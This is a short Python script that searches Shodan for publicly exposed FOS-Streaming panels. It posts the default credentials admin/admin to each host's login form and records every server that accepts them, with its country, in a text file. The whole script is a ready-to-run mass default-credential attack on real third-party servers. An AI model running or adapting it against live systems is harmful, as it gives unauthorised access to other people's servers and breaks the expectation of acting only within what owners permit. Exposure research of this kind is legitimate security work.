#!/usr/bin/env python
#
# fos.py
# Search SHODAN for Fos Streaming Servers with default logins.
#
# Author: random_robbie

import shodan
import json
import requests
import sys

# Configuration
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from common import get_api_key, http_url, open_output

# Optionally hardcode your Shodan API key here, or leave empty to use $SHODAN_API_KEY
API_KEY = ""
API_KEY = get_api_key(API_KEY)
SEARCH_FOR = 'title:"FOS-Streaming panel by Tyfix"'

session = requests.Session()

def login (IP,PORT,CC):
	try:
		paramsPost = {"password":"admin","submit":"Log in","username":"admin"}
		headers = {"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Upgrade-Insecure-Requests":"1","User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:54.0) Gecko/20100101 Firefox/54.0","Referer":http_url(IP, PORT)+"/","Connection":"close","Accept-Language":"en-US,en;q=0.5","Content-Type":"application/x-www-form-urlencoded"}
		cookies = {"PHPSESSID":"sfkdjljkhsdfjhks"}
		response = session.post(http_url(IP, PORT)+"/", data=paramsPost, headers=headers, cookies=cookies)
		if response.status_code == 302:
			print ("[*]Found Working FOS Streamer ... Logging to file.[*]")
			login = http_url(IP, PORT)+"/ -- Country: "+CC+""
			text_file = open("fos.txt", "a")
			text_file.write(""+login+"\n")
			text_file.close()
		else:
			print ("[*]Unable to login[*]")
	except Exception as e:
		print('Error: %s' % e)



	
	
try:
        # Setup the api
		api = shodan.Shodan(API_KEY)

        # Perform the search
		result = api.search(SEARCH_FOR)

        # Loop through the matches and print each IP
		for service in result['matches']:
				IP = str(service['ip_str'])
				PORT = str(service['port'])
				CC = service['location']['country_name']
				login (IP,PORT,CC)

				
except Exception as e:
		print('Error: %s' % e)
		sys.exit(1)